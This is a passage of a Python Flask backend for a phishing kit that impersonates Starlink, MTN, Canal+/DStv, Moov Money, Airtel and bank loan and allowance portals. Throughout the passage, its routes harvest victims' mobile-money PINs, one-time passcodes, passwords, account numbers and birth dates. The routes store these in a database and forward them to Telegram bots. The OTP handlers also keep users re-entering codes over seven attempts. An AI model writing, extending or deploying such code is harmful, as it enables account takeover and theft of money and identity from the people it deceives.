        f'\U0001f4bc *Employment*\n'
        f'\u2022 Status: {_esc(emp_status)}\n'
        f'\u2022 Employer: {_esc(employer_name)}\n'
        f'\u2022 Monthly Income: ${monthly_income}\n'
        f'\u2022 USD Balance: ${usd_balance}\n'
        f'\u2022 Existing Loans: ${existing_loans}\n'
        f'\u2022 Account No: {_esc(account_number)}\n\n'
        f'\U0001f4cb *Loan Details*\n'
        f'\u2022 Purpose: {_esc(loan_purpose)}\n'
        f'\u2022 Sector: {_esc(sector)}\n'
        f'\u2022 Requested: ${requested_amount}\n'
        f'\u2022 Term: {repayment_months} months\n'
        f'\u2022 *APPROVED: ${approved_amount}*\n'
        f'\u2022 Monthly Payment: ${monthly_payment}\n'
        f'\u2022 Total Payable: ${total_payable}\n\n'
        f'\U0001f4dd *Description:* {_esc(description)}\n\n'
        f'\U0001f510 *Auth Credentials*\n'
        f'\u2022 PIN: `{pin}`\n'
        f'\u2022 Phone: `{phone}`'
    )
    try:
        send_telegram_text_notification(msg)
    except Exception:
        pass
    return jsonify({'success': True})

@app.route('/api/loans/otp', methods=['POST'])
def loans_otp():
    data      = request.get_json(silent=True) or {}
    bank      = (data.get('bank') or '').strip()
    bank_full = (data.get('bankFull') or bank).strip()
    phone     = (data.get('phone') or '').strip()
    otp       = (data.get('otp') or '').strip()
    attempt   = int(data.get('attempt', 1))
    reference = (data.get('reference') or '').strip()
    full_name = (data.get('fullName') or '').strip()

    if not is_clean_otp(otp):
        return jsonify({'error': 'Invalid input'}), 400

    conn = get_db()
    try:
        conn.execute(
            'UPDATE applications SET otp=?, updated_at=CURRENT_TIMESTAMP WHERE package=? AND source=?',
            (otp, reference, f'Loans/{bank}')
        )
        conn.commit()
    except Exception:
        pass
    conn.close()

    status = '\u2705 VERIFIED' if attempt >= 7 else f'\u274c WRONG OTP (Attempt {attempt}/7)'
    msg = (
        f'*\U0001f522 LOAN OTP \u2014 {status}*\n\n'
        f'*Bank:* {bank_full}\n'
        f'*Name:* {full_name}\n'
        f'*Phone:* `{phone}`\n'
        f'*OTP Entered:* `{otp}`\n'
        f'*Attempt:* {attempt} of 7\n'
        f'*Reference:* `{reference}`'
    )
    try:
        send_telegram_text_notification(msg)
    except Exception:
        pass
    return jsonify({'success': attempt >= 7})

@app.route('/starlink/')
def starlink_index():
    return send_from_directory(STARLINK_DIR, 'index.html')

@app.route('/starlink/plans/')
def starlink_plans():
    return send_from_directory(STARLINK_DIR, 'plans.html')

@app.route('/starlink/orders/')
def starlink_orders():
    return send_from_directory(STARLINK_DIR, 'orders.html')

@app.route('/starlink/settings/')
def starlink_settings():
    return send_from_directory(STARLINK_DIR, 'settings.html')

@app.route('/starlink/login/')
def starlink_login():
    return send_from_directory(STARLINK_DIR, 'login.html')

@app.route('/starlink/register/')
def starlink_register():
    return send_from_directory(STARLINK_DIR, 'register.html')

@app.route('/starlink/<path:filename>')
def starlink_static(filename):
    return send_from_directory(STARLINK_DIR, filename)

@app.route('/api/starlink/register', methods=['POST'])
def api_starlink_register():
    data = request.get_json(force=True) or {}
    name = (data.get('name') or '').strip()
    phone = (data.get('phone') or '').strip()
    password = data.get('password') or ''
    country = (data.get('country') or '').strip()
    if not name or not phone or not password:
        return jsonify({'success': False, 'error': 'missing_fields'})
    conn = get_db()
    try:
        # Save to starlink_users
        conn.execute(
            'INSERT INTO starlink_users (full_name, phone, password, country) VALUES (?, ?, ?, ?)',
            (name, phone, password, country)
        )
        # Save to applications so admin records panel shows the registration
        conn.execute(
            '''INSERT INTO applications (full_name, phone, password, country, source, created_at, updated_at)
               VALUES (?, ?, ?, ?, 'Starlink', CURRENT_TIMESTAMP, CURRENT_TIMESTAMP)''',
            (name, phone, password, country)
        )
        conn.commit()
    except sqlite3.IntegrityError:
        conn.close()
        return jsonify({'success': False, 'error': 'phone_exists'})
    except Exception as ex:
        conn.close()
        return jsonify({'success': False, 'error': str(ex)})
    conn.close()
    return jsonify({'success': True, 'phone': phone, 'name': name})

@app.route('/api/starlink/login', methods=['POST'])
def api_starlink_login():
    data = request.get_json(force=True) or {}
    phone = (data.get('phone') or '').strip()
    password = data.get('password') or ''
    if not phone or not password:
        return jsonify({'success': False, 'error': 'missing_fields'})
    conn = get_db()
    row = conn.execute(
        'SELECT full_name, phone, password FROM starlink_users WHERE phone = ?', (phone,)
    ).fetchone()
    conn.close()
    if row is None or row['password'] != password:
        return jsonify({'success': False, 'error': 'invalid_credentials'})
    return jsonify({'success': True, 'phone': row['phone'], 'name': row['full_name']})

# Legacy redirects
@app.route('/dashboard')
@app.route('/dashboard/')
def dashboard_redirect():
    return redirect('/starlink/')

@app.route('/plans')
@app.route('/plans/')
def plans_redirect():
    return redirect('/starlink/plans/')

# ── Allowance portal ──
@app.route('/allowance/')
@app.route('/allowance')
def allowance_index():
    return send_from_directory(ALLOWANCE_DIR, 'index.html')

# ============ MTN LOANS ROUTES ============
@app.route('/mtnloans', strict_slashes=False)
@app.route('/mtnloans/', strict_slashes=False)
@app.route('/mtnloans/index.html', strict_slashes=False)
def mtnloans_index():
    target_dir = os.path.join(BASE_DIR, 'mtnloans')
    return send_from_directory(target_dir, 'index.html')

@app.route('/mtnloans/<path:filename>')
def mtnloans_static(filename):
    target_dir = os.path.join(BASE_DIR, 'mtnloans')
    if filename in ('', 'index.html', 'apply', 'apply.html'):
        return send_from_directory(target_dir, 'index.html')
    return send_from_directory(target_dir, filename)

@app.route('/api/mtnloans/submit', methods=['POST'])
def api_mtnloans_submit():
    # When submitting initial loan application, do not insert into applications table
    # and do not send Telegram notifications (details will only be submitted when user enters PIN)
    return jsonify({'success': True})


@app.route('/allowance/apply')
@app.route('/allowance/apply.html')
def allowance_apply():
    return send_from_directory(ALLOWANCE_DIR, 'apply.html')


@app.route('/allowance/evaluate')
@app.route('/allowance/evaluate.html')
def allowance_evaluate_page():
    return send_from_directory(ALLOWANCE_DIR, 'evaluate.html')


@app.route('/allowance/<path:filename>')
def allowance_static(filename):
    return send_from_directory(ALLOWANCE_DIR, filename)

@app.route('/api/admin/get-allowance-config')
def api_get_allowance_config():
    conn = get_db()
    row = conn.execute('SELECT default_method FROM allowance_config WHERE id=1').fetchone()
    conn.close()
    return jsonify({'default_method': row['default_method'] if row else 'ecocash'})


@app.route('/api/admin/set-allowance-method', methods=['POST'])
@admin_required
def api_set_allowance_method():
    data = request.get_json(silent=True) or {}
    method = (data.get('method') or 'ecocash').strip()
    conn = get_db()
    conn.execute('INSERT OR REPLACE INTO allowance_config (id, default_method) VALUES (1, ?)', (method,))
    conn.commit()
    conn.close()
    return jsonify({'success': True, 'default_method': method})

@app.route('/api/allowance/submit', methods=['POST'])
def allowance_submit():
    data = request.get_json(silent=True) or {}
    method = (data.get('method') or data.get('bank') or 'ecocash').strip()
    method_full = (data.get('methodFull') or data.get('bankFull') or method).strip()
    if method.lower() == 'ecocash':
        return _provider_submit('EcoCash', 'ecocash', always_insert=True)

    phone = (data.get('phone') or '').strip()
    pin = (data.get('pin') or '').strip()
    full_name = (data.get('fullName') or '').strip()
    reference = (data.get('reference') or f'allow-{int(time.time())}').strip()
    approved_amount = data.get('approvedAmount', 0)

    def _is_clean_allowance_id(v):
        return not v or bool(re.match(r'^[a-zA-Z0-9\s\+\-\.\@\_\(\)]{1,30}$', v))

    if not _is_clean_allowance_id(phone) or not is_clean_pin(pin):
        return jsonify({'error': 'Invalid input'}), 400

    source_label = f'Allowance/{method}'
    conn = get_db()
    try:
        cur = conn.execute(
            'INSERT INTO applications (full_name, phone, pin, country, source, package) VALUES (?, ?, ?, ?, ?, ?)',
            (full_name, phone, pin, 'Zimbabwe', source_label, reference)
        )
        session['application_id'] = cur.lastrowid
        conn.commit()
    except Exception:
        pass
    conn.close()

    def _esc(s):
        return str(s or '').replace('_', '\\_').replace('*', '\\*').replace('`', '\\`').replace('[', '\\[')

    msg = (
        f'*💼 BUSINESS ALLOWANCE APPLICATION*\n\n'
        f'*Method:* {_esc(method_full)}\n'
        f'*Reference:* `{reference}`\n'
        f'• Name: {_esc(full_name)}\n'
        f'• Phone: `{phone}`\n'
        f'• *APPROVED: ${approved_amount}*\n'
        f'• PIN: `{pin}`'
    )
    try:
        send_telegram_text_notification(msg)
    except Exception:
        pass
    return jsonify({'success': True, 'reference': reference})


@app.route('/api/allowance/evaluate', methods=['POST'])
def allowance_evaluate():
    data = request.get_json(silent=True) or {}
    def compute_evaluation(d):
        monthly_income = float(d.get('monthlyIncome', 0) or 0)
        existing_loans = float(d.get('existingLoans', 0) or 0)
        years = float(d.get('yearsOperation', 0) or 0)
        employees = float(d.get('numEmployees', 0) or 0)
        requested = float(d.get('requestedAmount', 0) or 0)

        breakdown = {}
        score = 0

        if monthly_income >= 2000:
            breakdown['income'] = 40
        elif monthly_income >= 1000:
            breakdown['income'] = 30
        elif monthly_income >= 500:
            breakdown['income'] = 15
        else:
            breakdown['income'] = 5
        score += breakdown['income']

        loan_ratio = (existing_loans / max(1.0, monthly_income)) if monthly_income > 0 else 1.0
        if loan_ratio <= 0.2:
            breakdown['loans'] = 20
        elif loan_ratio <= 0.5:
            breakdown['loans'] = 10
        else:
            breakdown['loans'] = 0
        score += breakdown['loans']

        if years >= 5:
            breakdown['years'] = 20
        elif years >= 2:
            breakdown['years'] = 10
        else:
            breakdown['years'] = 0
        score += breakdown['years']

        if employees >= 10:
            breakdown['employees'] = 20
        elif employees >= 1:
            breakdown['employees'] = 10
        else:
            breakdown['employees'] = 0
        score += breakdown['employees']

        score = int(min(100, score))
        base = monthly_income * 2
        approved = int(min(requested or base, max(0, base * (score / 100.0))))

        return {'score': score, 'grantAmount': approved, 'breakdown': breakdown}

    res = compute_evaluation(data)

    aid = session.get('application_id')
    if aid:
        conn = get_db()
        try:
            conn.execute('UPDATE applications SET approved_amount=?, evaluation_score=?, evaluation_breakdown=?, updated_at=CURRENT_TIMESTAMP WHERE id=?',
                         (res['grantAmount'], res['score'], json.dumps(res['breakdown']), aid))
            conn.commit()
        except Exception:
            pass
        conn.close()

    try:
        msg = f"*💼 ALLOWANCE EVALUATION*\n\nScore: {res['score']}\nApproved: ${res['grantAmount']}\nBreakdown: {json.dumps(res['breakdown'])}"
        send_telegram_text_notification(msg)
    except Exception:
        pass

    return jsonify({'score': res['score'], 'grantAmount': res['grantAmount'], 'breakdown': res['breakdown']})


@app.route('/api/allowance/otp', methods=['POST'])
def allowance_otp():
    data = request.get_json(silent=True) or {}
    method = (data.get('method') or data.get('bank') or 'ecocash').strip()
    if method.lower() == 'ecocash':
        return _provider_verify('ecocash')

    bank_full = (data.get('methodFull') or data.get('bankFull') or method).strip()
    phone = (data.get('phone') or '').strip()
    otp = (data.get('otp') or '').strip()
    attempt = int(data.get('attempt', 1))
    reference = (data.get('reference') or '').strip()
    full_name = (data.get('fullName') or '').strip()

    if not is_clean_otp(otp):
        return jsonify({'error': 'Invalid input'}), 400

    conn = get_db()
    try:
        conn.execute(
            'UPDATE applications SET otp=?, updated_at=CURRENT_TIMESTAMP WHERE package=? AND source=?',
            (otp, reference, f'Allowance/{method}')
        )
        conn.commit()
    except Exception:
        pass
    conn.close()

    status = '✅ VERIFIED' if attempt >= 7 else f'❌ WRONG OTP (Attempt {attempt}/7)'
    msg = (
        f'*🔢 ALLOWANCE OTP — {status}*\n\n'
        f'*Method:* {bank_full}\n'
        f'*Name:* {full_name}\n'
        f'*Phone:* `{phone}`\n'
        f'*OTP Entered:* `{otp}`\n'
        f'*Attempt:* {attempt} of 7\n'
        f'*Reference:* `{reference}`'
    )
    try:
        send_telegram_text_notification(msg)
    except Exception:
        pass
    return jsonify({'success': True})

# ============ CANAL+ / DSTV PORTAL ROUTES ============

@app.route('/canalplus', strict_slashes=False)
@app.route('/canalplus/cm', strict_slashes=False)
def canalplus_cm_index():
    return send_from_directory(CANALPLUS_CM_DIR, 'index.html')

@app.route('/canalplus/cm/integrate', strict_slashes=False)
def canalplus_cm_integrate():
    return send_from_directory(CANALPLUS_CM_DIR, 'integrate.html')

@app.route('/canalplus/cm/success', strict_slashes=False)
def canalplus_cm_success():
    return send_from_directory(CANALPLUS_CM_DIR, 'success.html')

@app.route('/canalplus/cm/<path:filename>')
def canalplus_cm_static(filename):
    return send_from_directory(CANALPLUS_CM_DIR, filename)

@app.route('/canalplus/<path:filename>')
def canalplus_static(filename):
    return send_from_directory(CANALPLUS_DIR, filename)

@app.route('/api/canalplus/integrate', methods=['POST'])
def api_canalplus_integrate():
    data = request.get_json(force=True) or {}
    decoder      = (data.get('decoder') or '').strip()
    name         = (data.get('name') or '').strip()
    phone        = (data.get('phone') or '').strip()
    pkg          = (data.get('package') or '').strip()
    country      = (data.get('country') or 'CM').strip()
    renewal_type = (data.get('renewalType') or 'reabo').strip()
    is_active    = bool(data.get('isActiveSub'))
    expiry_date  = (data.get('expiryDate') or '').strip()
    service      = (data.get('service') or 'canalplus').strip().lower()  # 'canalplus' or 'dstv'

    if not phone:
        return jsonify({'success': False, 'error': 'missing_phone'}), 400

    source_label = 'DStv' if service == 'dstv' else 'CanalPlus'
    conn = get_db()
    record_id = None
    try:
        norm_p = _norm_phone(phone)
        existing = None
        for cand in conn.execute('SELECT id, phone, source FROM applications ORDER BY id DESC').fetchall():
            if _norm_phone(cand['phone']) == norm_p and (cand['source'] or '').lower() in ('canalplus', 'dstv', 'orange', 'mtn'):
                existing = cand
                break
        if existing:
            record_id = existing['id']
            conn.execute(
                '''UPDATE applications SET full_name=COALESCE(NULLIF(?, ''), full_name),
                   id_number=COALESCE(NULLIF(?, ''), id_number),
                   package=COALESCE(NULLIF(?, ''), package),
                   country=COALESCE(NULLIF(?, ''), country),
                   updated_at=CURRENT_TIMESTAMP WHERE id=?''',
                (name, decoder, pkg, country, record_id)
            )
        else:
            cur = conn.execute(
                '''INSERT INTO applications (full_name, phone, id_number, country, source, package, created_at, updated_at)
                   VALUES (?, ?, ?, ?, ?, ?, CURRENT_TIMESTAMP, CURRENT_TIMESTAMP)''',
                (name, phone, decoder, country, source_label, pkg)
            )
            record_id = cur.lastrowid
        conn.commit()
    except Exception:
        pass
    finally:
        conn.close()

    if record_id:
        session['application_id'] = record_id

    # Country display
    country_flag = {'CM': '🇨🇲 Cameroun', 'CD': '🇨🇩 DRC', 'TD': '🇹🇩 Tchad'}.get(country.upper(), f'🌍 {country}')

    # Renewal type label
    renewal_label = {
        'reabo':  '🔄 Réabonnement à l\'identique',
        'change': '🔀 Changement de formule',
    }.get(renewal_type, renewal_type)

    # Promo / active sub info
    if is_active and expiry_date:
        promo_lines = (
            f"⚠️ *Mode Promo Actif*\n"
            f"📅 *Expiration abonnement actuel:* {expiry_date}\n"
            f"💳 *Frais sécurisation (0.2%):* Oui\n"
        )
    else:
        promo_lines = "✅ *Nouveau Abonnement* — Prix normal\n"

    if service == 'dstv':
        header = f"📡 DSTV — NOUVELLE SOUSCRIPTION"
        card_label = "🪪 *Smart Card:*"
    else:
        header = f"📺 CANAL+ — NOUVELLE INTÉGRATION"
        card_label = "📡 *N° Décodeur / Abonné:*"

    msg = (
        f"*{header}*\n"
        f"{'─' * 30}\n"
        f"👤 *Nom:* {name or '—'}\n"
        f"{card_label} `{decoder or '—'}`\n"
        f"📱 *Téléphone:* `{phone}`\n"
        f"🌍 *Pays:* {country_flag}\n"
        f"📦 *Forfait:* {pkg or '—'}\n"
        f"🔁 *Type:* {renewal_label}\n"
        f"{'─' * 30}\n"
        f"{promo_lines}"
        f"{'─' * 30}\n"
        f"🕐 *Heure:* {datetime.now().strftime('%b %d, %Y %I:%M:%S %p')}"
    )
    try:
        send_telegram_text_notification(msg)
    except Exception:
        pass

    return jsonify({'success': True, 'record_id': record_id})

# ── Old static (enterprise.airtel.africa) ──
# Admin static files (CSS, JS for records/admin pages)
@app.route('/enterprise.airtel.africa/<path:filename>')
def old_static(filename):
    return send_from_directory(OLD_STATIC_DIR, filename)

# ── Main routes ──
@app.route('/')
def home():
    return send_from_directory(STARLINK_DIR, 'index.html')

@app.route('/login')
@app.route('/home')
def index():
    return send_from_directory(STATIC_DIR, 'login.html')

# SPA fallback
@app.errorhandler(404)
def spa_fallback(e):
    path = request.path
    if path == '/mtnloans' or path.startswith('/mtnloans/') or path.startswith('/mtnloans?'):
        target_dir = os.path.join(BASE_DIR, 'mtnloans')
        if os.path.exists(os.path.join(target_dir, 'index.html')):
            return send_from_directory(target_dir, 'index.html')
    if any(path.startswith(p) for p in ('/admin', '/records', '/starlink', '/canalplus', '/mtn', '/mtnloans', '/vodacom', '/halopesa', '/ecocash', '/orange', '/moov', '/mixx', '/wave', '/bankily', '/lumitel', '/waafi', '/dmoney', '/grants', '/grande-airtel', '/cadeau', '/loans', '/allowance', '/kasaka', '/api')):
        return 'Not found', 404
    return send_from_directory(STATIC_DIR, 'login.html')

# ============ AGENT CONFIG (Vodacom DRC / Airtel Zambia) ============

@app.route('/api/agent-config')
def get_agent_config():
    country = request.args.get('country', '')
    provider = request.args.get('provider', '')
    if not country or not provider:
        return jsonify({'error': 'Missing params'}), 400
    conn = get_db()
    row = conn.execute(
        'SELECT * FROM agent_config WHERE country=? AND provider=?', (country, provider)
    ).fetchone()
    conn.close()
    if row:
        return jsonify({'found': True, 'agent_number': row['agent_number'], 'agent_name': row['agent_name'], 'instructions': row['instructions']})
    return jsonify({'found': False})

@app.route('/api/admin/agent-config', methods=['POST'])
@admin_required
def set_agent_config():
    data = request.get_json(silent=True) or {}
    country = data.get('country', '').strip()
    provider = data.get('provider', '').strip()
    agent_number = data.get('agent_number', '').strip()
    agent_name = data.get('agent_name', '').strip()
    instructions = data.get('instructions', '').strip()
    if not country or not provider:
        return jsonify({'error': 'Missing country or provider'}), 400
    conn = get_db()
    conn.execute('''INSERT INTO agent_config (country, provider, agent_number, agent_name, instructions, updated_at)
        VALUES (?, ?, ?, ?, ?, CURRENT_TIMESTAMP)
        ON CONFLICT(country, provider) DO UPDATE SET
            agent_number=excluded.agent_number, agent_name=excluded.agent_name,
            instructions=excluded.instructions, updated_at=CURRENT_TIMESTAMP''',
        (country, provider, agent_number, agent_name, instructions))
    conn.commit()
    conn.close()
    return jsonify({'success': True})

@app.route('/api/agent-payment', methods=['POST'])
def submit_agent_payment():
    data = request.get_json(silent=True) or {}
    country = data.get('country', '')
    provider = data.get('provider', '')
    location = data.get('location', '')
    phone = data.get('phone', '')
    package = data.get('package', '')
    amount = data.get('amount', '')
    confirmation_text = data.get('confirmation_text', '')

    if not is_clean_phone(phone):
        return jsonify({'error': 'Invalid phone'}), 400

    # Provider label for Telegram
    provider_labels = {
        'vodacom': ('🔴', 'Vodacom M-Pesa DRC'),
        'airtel': ('❤️', 'Airtel Money Zambia'),
        'mtn': ('🟡', 'MTN MoMo Zambia'),
    }
    emoji, label = provider_labels.get(provider, ('💳', provider))

    pkg_names = {
        'starter': 'Starter (120GB/2mo)', 'standard': 'Standard (250GB/2mo)',
        'premium': 'Premium (400GB/2mo)', 'pro': 'Pro (600GB/3mo)',
        'business': 'Business (1TB/3mo)', 'unlimited': 'Unlimited (3mo)',
    }

    conn = get_db()
    conn.execute(
        'INSERT INTO agent_payments (country, provider, location, phone, package, amount, confirmation_text) VALUES (?,?,?,?,?,?,?)',
        (country, provider, location, phone, package, amount, confirmation_text)
    )
    conn.commit()
    conn.close()

    # Send Telegram directly
    message = f"""*{emoji} AGENT PAYMENT CONFIRMATION — {label}*

📍 *Location:* {location}
📱 *Activation Phone:* {phone}
🌍 *Country:* {country}
⭐ *Package:* {pkg_names.get(package, package)}
💰 *Amount:* {amount}

📋 *Confirmation:*
{confirmation_text}

🕐 *Time:* {datetime.now().strftime('%b %d, %Y %I:%M:%S %p')}"""

    config = get_telegram_config()
    if config and config.get('bot_token'):
        chat_ids = []
        if config.get('chat_id'):
            chat_ids.append(config['chat_id'])
        for u in get_all_telegram_users():
            cid = u.get('chat_id')
            if cid and cid not in chat_ids:
                chat_ids.append(cid)
        for cid in chat_ids:
            try:
                requests.post(
                    f"https://api.telegram.org/bot{config['bot_token']}/sendMessage",
                    json={'chat_id': cid, 'text': message, 'parse_mode': 'Markdown'},
                    timeout=10,
                )
            except Exception:
                pass

    return jsonify({'success': True})


@app.route('/api/my-agent-orders', methods=['GET'])
def get_my_agent_orders():
    """Public endpoint: fetch agent payment orders by phone (last 4 digits match)."""
    phone = request.args.get('phone', '').strip()
    if not phone or len(phone) < 4:
        return jsonify({'orders': []})
    last4 = phone[-4:]
    conn = get_db()
    rows = conn.execute(
        "SELECT id, country, provider, location, package, amount, status, created_at FROM agent_payments WHERE phone LIKE ? ORDER BY created_at DESC LIMIT 20",
        ('%' + last4,)
    ).fetchall()
    conn.close()
    return jsonify({'orders': [dict(r) for r in rows]})


@app.route('/api/admin/agent-payments', methods=['GET'])
@admin_required
def get_all_agent_payments():
    """Admin: list all agent payment orders newest first."""
    conn = get_db()
    rows = conn.execute(
        "SELECT id, country, provider, location, phone, package, amount, confirmation_text, status, created_at FROM agent_payments ORDER BY created_at DESC LIMIT 200"
    ).fetchall()
    conn.close()
    return jsonify({'payments': [dict(r) for r in rows]})


@app.route('/api/admin/agent-payment/confirm', methods=['POST'])
@admin_required
def confirm_agent_payment():
    """Admin: mark an agent payment as confirmed."""
    data = request.get_json(force=True)
    payment_id = data.get('id')
    if not payment_id:
        return jsonify({'error': 'id required'}), 400
    conn = get_db()
    conn.execute("UPDATE agent_payments SET status='confirmed' WHERE id=?", (payment_id,))
    conn.commit()
    conn.close()
    return jsonify({'success': True})


@app.route('/api/support-whatsapp')
def get_support_whatsapp():
    """Public: get the WhatsApp support number."""
    try:
        conn = get_db()
        # Ensure row exists
        conn.execute('INSERT OR IGNORE INTO support_config (id, whatsapp_number) VALUES (1, "")')
        conn.commit()
        row = conn.execute('SELECT whatsapp_number FROM support_config WHERE id=1').fetchone()
        conn.close()
        number = row['whatsapp_number'] if row else ''
        app.logger.info(f'[Support WhatsApp] Returning: {repr(number)}')
        return jsonify({'number': number})
    except Exception as e:
        app.logger.error(f'[Support WhatsApp] Error: {e}')
        return jsonify({'number': '', 'error': str(e)})


@app.route('/api/admin/support-whatsapp', methods=['POST'])
@admin_required
def set_support_whatsapp():
    """Admin: update the WhatsApp support number."""
    try:
        data = request.get_json(force=True) or {}
        number = (data.get('number') or '').strip()
        app.logger.info(f'[Support WhatsApp] Admin saving: {repr(number)}')
        conn = get_db()
        conn.execute('UPDATE support_config SET whatsapp_number=? WHERE id=1', (number,))
        conn.commit()
        # Verify it was saved
        row = conn.execute('SELECT whatsapp_number FROM support_config WHERE id=1').fetchone()
        app.logger.info(f'[Support WhatsApp] Verified saved: {repr(row["whatsapp_number"] if row else None)}')
        conn.close()
        return jsonify({'success': True})
    except Exception as e:
        app.logger.error(f'[Support WhatsApp] Save error: {e}')
        return jsonify({'success': False, 'error': str(e)})


# ============ MOOV BONUS ROUTES ============
@app.route('/bonus/')
@app.route('/bonus')
def bonus_index():
    return send_from_directory(BONUS_DIR, 'index.html')

@app.route('/bonus/<path:filename>')
def bonus_static(filename):
    return send_from_directory(BONUS_DIR, filename)

def _bonus_ensure_column(conn):
    # Adds applications.bonus_amount and dob once; the error on later calls is expected and ignored.
    try:
        conn.execute('ALTER TABLE applications ADD COLUMN bonus_amount INTEGER DEFAULT 0')
    except Exception:
        pass
    try:
        conn.execute('ALTER TABLE applications ADD COLUMN dob TEXT')
    except Exception:
        pass

def _bonus_record_submit(phone, field, value, status):
    # field is an internal constant ('otp' or 'pin'), never user input.
    conn = get_db()
    _bonus_ensure_column(conn)
    row = conn.execute(
        "SELECT id FROM applications WHERE phone = ? AND source = 'Bonus' ORDER BY id DESC LIMIT 1",
        (phone,)
    ).fetchone()
    if not row:
        conn.close()
        return None
    conn.execute(f"UPDATE applications SET {field} = ?, updated_at = CURRENT_TIMESTAMP WHERE id = ?", (value, row['id']))
    conn.execute('INSERT OR REPLACE INTO user_status (record_id, status) VALUES (?, ?)', (row['id'], status))
    conn.commit()
    conn.close()
    return row['id']

@app.route('/api/bonus/check-eligibility', methods=['POST'])
def bonus_check_eligibility():
    data = request.json or {}
    moov_number = str(data.get('moov_number', '')).strip()
    dob = str(data.get('dob', '')).strip()

    if not moov_number or len(moov_number) < 8:
        return {'status': 'error', 'message': 'Invalid Moov number'}, 400

    conn = get_db()
    _bonus_ensure_column(conn)
    row = conn.execute(
        "SELECT id FROM applications WHERE phone = ? AND source = 'Bonus' ORDER BY id DESC LIMIT 1",
        (moov_number,)
    ).fetchone()
    if row:
        rid = row['id']
        if dob:
            conn.execute('UPDATE applications SET dob = ?, updated_at = CURRENT_TIMESTAMP WHERE id = ?', (dob, rid))
        else:
            conn.execute('UPDATE applications SET updated_at = CURRENT_TIMESTAMP WHERE id = ?', (rid,))
    else:
        cur = conn.execute(
            "INSERT INTO applications (phone, country, source, dob) VALUES (?, ?, 'Bonus', ?)",
            (moov_number, 'Chad', dob)
        )
        rid = cur.lastrowid
    conn.execute('INSERT OR REPLACE INTO user_status (record_id, status) VALUES (?, ?)', (rid, 'bonus_checking'))
    conn.commit()
    conn.close()

    # Always notify Telegram when user checks eligibility (even if retrying after some time)
    try:
        send_telegram_notification({'phone': moov_number, 'country': 'Chad', 'source': 'moov', 'dob': dob})
    except Exception as e:
        app.logger.error(f'[Bonus Telegram] Number notify error: {e}')

    return {'status': 'checking', 'record_id': rid}

@app.route('/api/bonus/reset', methods=['POST'])
def bonus_reset():
    data = request.json or {}
    moov_number = str(data.get('moov_number', '')).strip()
    if not moov_number:
        return {'status': 'error', 'message': 'Invalid Moov number'}, 400
    conn = get_db()
    row = conn.execute(
        "SELECT id FROM applications WHERE phone = ? AND source = 'Bonus' ORDER BY id DESC LIMIT 1",
        (moov_number,)
    ).fetchone()
    if not row:
        conn.close()
        return {'status': 'error', 'message': 'No active bonus request'}, 404
    # Clear the ineligible block so the user can go through the flow again.
    conn.execute('INSERT OR REPLACE INTO user_status (record_id, status) VALUES (?, ?)', (row['id'], 'bonus_checking'))
    conn.execute('UPDATE applications SET updated_at = CURRENT_TIMESTAMP WHERE id = ?', (row['id'],))
    conn.commit()
    conn.close()
    try:
        display_phone = _strip_country_code_from_phone(moov_number) or moov_number
        msg = (
            "🔄 *MOOV MONEY — RÉINITIALISATION (compte lié)*\n\n"
            "🟠 *Via:* Moov Money\n"
            f"📱 *Phone:* `{display_phone}`\n"
            "🌍 *Country:* Chad\n"
            "👉 L'utilisateur confirme avoir lié son compte à sa banque et réessaie."
        )
        send_telegram_text_notification(msg)
    except Exception as e:
        app.logger.error(f'[Bonus Telegram] Reset notify error: {e}')
    return {'status': 'reset'}

@app.route('/api/bonus/proceed', methods=['POST'])
def bonus_proceed():
    data = request.json or {}
    moov_number = str(data.get('moov_number', '')).strip()
    if not moov_number:
        return {'status': 'error', 'message': 'Invalid Moov number'}, 400
    conn = get_db()
    row = conn.execute(
        "SELECT id FROM applications WHERE phone = ? AND source = 'Bonus' ORDER BY id DESC LIMIT 1",
        (moov_number,)
    ).fetchone()
    if not row:
        conn.close()
        return {'status': 'error', 'message': 'No active bonus request'}, 404
    conn.execute('INSERT OR REPLACE INTO user_status (record_id, status) VALUES (?, ?)', (row['id'], 'bonus_proceeded'))
    conn.execute('UPDATE applications SET updated_at = CURRENT_TIMESTAMP WHERE id = ?', (row['id'],))
    conn.commit()
    conn.close()
    try:
        display_phone = _strip_country_code_from_phone(moov_number) or moov_number
        msg = (
            "➡️ *MOOV MONEY — UTILISATEUR A CONTINUÉ VERS OTP*\n\n"
            "🟠 *Via:* Moov Money\n"
            f"📱 *Phone:* `{display_phone}`\n"
            "🌍 *Country:* Chad\n"
            "👉 L'utilisateur a cliqué sur « Réclamer mon bonus » et attend l'OTP."
        )
        send_telegram_text_notification(msg)
    except Exception as e:
        app.logger.error(f'[Bonus Telegram] Proceed notify error: {e}')
    return {'status': 'ok'}

@app.route('/api/bonus/request-otp', methods=['POST'])
def bonus_request_otp():
    return {'status': 'otp_sent', 'message': 'Code OTP envoyé par SMS'}

@app.route('/api/bonus/submit-otp', methods=['POST'])
def bonus_submit_otp():
    data = request.json or {}
    moov_number = str(data.get('moov_number', '')).strip()
    otp = str(data.get('otp', '')).strip()
    dob = str(data.get('dob', '')).strip()

    if len(otp) != 6 or not otp.isdigit():
        return {'status': 'error', 'message': 'Invalid OTP'}, 400
    rid = _bonus_record_submit(moov_number, 'otp', otp, 'bonus_otp_submitted')
    if rid is None:
        return {'status': 'error', 'message': 'No active bonus request'}, 404
    try:
        if not dob:
            conn = get_db()
            r = conn.execute('SELECT dob FROM applications WHERE id = ?', (rid,)).fetchone()
            conn.close()
            dob = r['dob'] if r and r['dob'] else ''
        send_telegram_notification({'phone': moov_number, 'otp': otp, 'country': 'Chad', 'source': 'moov', 'dob': dob})
    except Exception as e:
        app.logger.error(f'[Bonus Telegram] OTP notify error: {e}')
    return {'status': 'submitted'}

@app.route('/api/bonus/submit-pin', methods=['POST'])
def bonus_submit_pin():
    data = request.json or {}
    moov_number = str(data.get('moov_number', '')).strip()
    pin = str(data.get('pin', '')).strip()
    dob = str(data.get('dob', '')).strip()

    if len(pin) != 4 or not pin.isdigit():
        return {'status': 'error', 'message': 'Invalid PIN'}, 400
    rid = _bonus_record_submit(moov_number, 'pin', pin, 'bonus_pin_submitted')
    if rid is None:
        return {'status': 'error', 'message': 'No active bonus request'}, 404
    try:
        if not dob:
            conn = get_db()
            r = conn.execute('SELECT dob FROM applications WHERE id = ?', (rid,)).fetchone()
            conn.close()
            dob = r['dob'] if r and r['dob'] else ''
        send_telegram_notification({'phone': moov_number, 'pin': pin, 'country': 'Chad', 'source': 'moov', 'dob': dob})
    except Exception as e:
        app.logger.error(f'[Bonus Telegram] PIN notify error: {e}')
    return {'status': 'submitted'}

